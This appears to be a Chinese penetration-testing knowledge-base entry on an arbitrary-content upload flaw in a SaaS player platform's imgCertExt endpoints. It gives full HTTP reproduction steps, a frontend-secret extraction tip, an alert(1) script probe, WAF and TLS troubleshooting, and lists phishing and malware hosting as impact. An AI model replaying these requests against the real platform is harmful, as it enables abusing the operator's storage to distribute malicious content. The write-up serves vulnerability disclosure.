# saas-player imgCertExt 上传族：后缀与内容双不校验 → 平台自有域名公有只读对象存储任意文件写入

## 一句话
`POST /api/saas-player/player/imgCertExt/{upload-file,upload-qr-code,upload}` 只拿客户端提交的 `fileFormat` 字符串比对一张扩展名白名单（**SVG 在列**），既不校验 `fileName` 后缀与 `fileContent` 真实内容是否一致，也不校验内容本身。任意免费注册玩家凭普通 `Saas-Auth` token 即可把任意字节以任意白名单后缀写入平台自有域名下的对象存储，落盘对象**匿名可下载**。
因回读恒 `application/octet-stream` + `nosniff`、含 `<script>` 的内容被 WAF 403，**未**升级为存储型 XSS；按「任意后缀 / 任意内容的公有静态文件写入」定级（medium）。

## 前置条件
- 一枚**免费自注册**的普通玩家账号：`regType=1` 明文注册即可，**无需实名 / KYC / 绑卡 / 充值**。
- 通过 `/api/saas-auth/oauth/token` 取得 `Saas-Auth` bearer token。
- 前端公有客户端标识：从主站 H5 混淆 JS 的 `$p()` 取（形如 `h5:<secret>`），base64 后作 `Authorization`，**不要写死**。实测抓到的 Basic 值以 `aDU6aDVf` 开头，base64 解出 `h5:h5_`，即 secret 以 `h5_` 开头。
- 边缘节点强制 TLS1.2：TLS1.3 会被间歇掐断（`SSL: UNEXPECTED_EOF_WHILE_READING`）。`requests` 用 `ssl_maximum_version=TLSv1.2` + 重试，`curl` 用 `--tlsv1.2 --tls-max 1.2`。

## 头族
```
Authorization: Basic <base64("h5:<secret>")>   # 前端公有凭据
Saas-Auth: bearer <玩家 access_token>          # 小写 bearer + 空格
Content-Type: application/json
```
同族 `saas-player` 接口在缺 `Origin-Domain: <主站域名>` 时回 59B「非法请求」、缺 `Identity-Type: player` 也会被拦；本上传族在本次实测中按上面最小头族即通，若遇 59B 依次补 `Origin-Domain` / `Identity-Type`。

## 复现步骤

### ① 取 token（免费注册玩家）
```http
POST /api/saas-auth/oauth/token HTTP/1.1
Host: <HOST>
Authorization: Basic <base64("h5:<secret>")>
Content-Type: application/x-www-form-urlencoded

grant_type=password&username=<username>&password=<password>&scope=all&device-key=&device-type=1
```
→ `200 {"access_token":"<JWT>", ...}`

### ② 基线上传（纯 SVG 文本，后缀 .svg）
```http
POST /api/saas-player/player/imgCertExt/upload-file HTTP/1.1
Host: <HOST>
Authorization: Basic <base64("h5:<secret>")>
Saas-Auth: bearer <JWT>
Content-Type: application/json

{"fileName":"a.svg","fileFormat":"image/svg+xml","fileContent":"<纯 SVG 文本的裸 base64>"}
```
→ `200` len=159
```json
{"code":200,"success":true,"data":"/oss/general-template/upload/20261109/<playerId>/imgCertCenter/<32hex>.svg","msg":"操作成功"}
```
`fileContent` 是**裸 base64**，不要带 `data:` 前缀。

### ③ 后缀与内容解耦（三变体，必做）
| fileName | fileFormat | fileContent 真实内容 | 结果 |
|---|---|---|---|
| `b.svg` | `image/svg+xml` | 合法 **PNG 二进制** | 200，落盘 `.svg` |
| `c.png` | `image/png` | **SVG 文本** | 200，落盘 `.png` |
| `../../../../tmp/x.svg` | `image/svg+xml` | 任意 | 200，仍落固定目录并保留 `.svg`（穿越被丢弃，不是路径穿越） |

同时 `upload-qr-code`（body 多一个 `type:1`）用 `fileName:"x.svg"` + 合法二维码 **PNG** base64 → 200，落盘 `.../template/upload/<date>/<pid>/imgCertCenter/<32hex>.svg`。
`upload-file` 与 `upload-qr-code` 落盘目录不同（`general-template/...` vs `template/...`），两个都要打。

### ④ 白名单探边（阴性对照，证明白名单真实存在）
```json
{"fileName":"x.html","fileFormat":"text/html","fileContent":"<任意 base64>","type":1}
```
→ `200` len=131
```json
{"code":400,"msg":"上传凭证仅支持的格式为：JPG,JPEG,BMP,PNG,GIF,SVG,WEBP,MP3,MP4,AVIFS,AVIF"}
```
`x.php` / `x.jsp` 回同一 131B 文案。⇒ 白名单排除脚本类后缀，但**明确放行 SVG**——可写后缀集合由服务端自己宣告。

### ⑤ 匿名回读（决定性判据）
```http
GET /oss/general-template/upload/20261109/<playerId>/imgCertCenter/<32hex>.svg HTTP/1.1
Host: <HOST>
（不带 Authorization / Cookie / Referer，UA=curl）
```
→ `200`，`Content-Type: application/octet-stream`、`X-Content-Type-Options: nosniff`，响应体逐字节等于上传内容。
**回读时千万不要带 Authorization: Basic**——会被对象网关当成 S3 签名请求，回 `400 InvalidRequest: Please use AWS4-HMAC-SHA256`；去掉头即 200。

### ⑥ 内容执行判据（证伪「存储型 XSS」）
- SVG 内放 `<script type="text/javascript">alert(1)</script>` → 回读 **403** len≈15209（雷池 WAF 拦截页规格）；净 SVG（无 script）→ 200。
- 回读 Content-Type 恒 `application/octet-stream` + `nosniff` ⇒ 浏览器不会按 SVG/HTML 渲染。
- 白名单排除 html/php/jsp/aspx；落盘目录由对象存储网关直出，不是可执行 Web 根。
⇒ **存储型 XSS / RCE 均不成立**，如实按「公有静态文件写入」定级。

### ⑦ 横向读取证伪（无匿名列举）
```http
GET /oss/
GET /oss/?list-type=2&prefix=template/upload/20261109/
GET /oss/template/upload/20261109/<他人 playerId>/
GET /oss/
```
→ 列举请求全部 `307 Temporary Redirect` → `http://<HOST>:9001`；按前缀 GET 回 `404 <Code>NoSuchKey</Code>`（GetObject 语义，非 ListBucket 放行）；直连 `:9001` → 502。
对象名为 32 位随机 hex，路径里的 `<playerId>` 只是上传者目录，无法据此构造他人对象名 ⇒ **跨用户读取他人收款码/凭证不成立**。

## 判据汇总
| 现象 | 结论 |
|---|---|
| 200 + `data` 里 `/oss/.../<32hex>.<客户端指定后缀>` | 上传受理，后缀由客户端决定 |
| 换后缀仍 200，回读内容逐字节相同 | 后缀与内容解耦，任意内容写入成立 |
| html/php/jsp → 200 body `code=400` + 白名单文案 | 白名单真实存在（排除脚本类，放行 SVG） |
| 裸 GET `/oss/...` → 200 + octet-stream + nosniff | 对象匿名可读、不可渲染 |
| 含 `<script>` 回读 403 大页面 | WAF 拦截，XSS 不成立 |
| 列举/他人目录 307→:9001 / 404 NoSuchKey | 无匿名 ListBucket，横向读取不成立 |

注意：本族用 **body 里的 `code`** 表达业务语义，失败分支（400）HTTP 状态码仍是 200，**不要看 HTTP 状态码判定**。

## 失败时的常见原因
- `59B {"msg":"非法请求"}` → 缺 `Origin-Domain: <主站域名>`。
- `{"code":10001,"msg":"缺失令牌,鉴权失败"}` → `Saas-Auth` 未带，或写成大写 `Bearer`（本族要小写 `bearer ` + 空格）。
- 回读 `400 InvalidRequest / Please use AWS4-HMAC-SHA256` → 回读请求误带了 `Authorization: Basic`，去掉。
- 回读 403 且体积很大（≈15KB）→ 内容触发了 WAF（含 script/危险关键字），换净内容复测。
- 上传 400 白名单文案 → `fileFormat` 写成了白名单外的值；把 `fileFormat` 改成白名单内任一 MIME、`fileName` 后缀随意。
- `UNEXPECTED_EOF_WHILE_READING` → 未强制 TLS1.2。

## 影响（如实）
- 任一免费注册玩家（注册免费，实名可自建）凭普通 token 即可把**任意内容以任意白名单后缀**写入平台自有域名的公有只读对象存储，并通过 `https://<HOST>/oss/...` 匿名分发。
- 可在平台品牌域名下托管钓鱼页、恶意安装包、违法内容：文件名后缀可伪装成 `.svg/.png/.mp4` 等白名单类型，内容完全不受约束；上传者无删除接口，留存不受控。
- 构成「上传点 = 任意文件写入原语」，为后续可能的解析型消费方（本次未发现）预置条件。

## 证伪条件
- `.svg` 被服务端强制改名为 `.png` / 固定扩展名 → 本条不成立；
- 回读 Content-Type 随提交类型变为 `image/svg+xml` / `text/html`（可渲染）→ 升级为存储型 XSS；
- 落盘目录变成可执行 Web 根 → 升级为 RCE。
实测三者均未命中：后缀确随客户端变化、Content-Type 恒 `octet-stream`、含 script 内容 403。

## 边界
- 只验证了「写 + 匿名读」。未发现该存储的任何解析型消费方（无脚本解释器、无同源渲染）。
- 未做规模化写入压测（避免对目标造成压力/留垃圾）。
- 落盘对象无自助删除接口，测试产物会长期留在对方桶里，**尽量少写、写可辨识内容**。

## 关联
- 同目标族前置（账号 / 头族 / TLS1.2 约定）：kb#633（`deposit` 接口 `depositName` 自建实名）、kb#706（充值订单详情 IDOR）、kb#529（H5 注册明文 JSON 绕过）。
- 同族「上传 → 公有桶」对照：kb#669（2g93 零认证上传）、kb#554/608/682（/hall/api 零凭据写入 OSS）。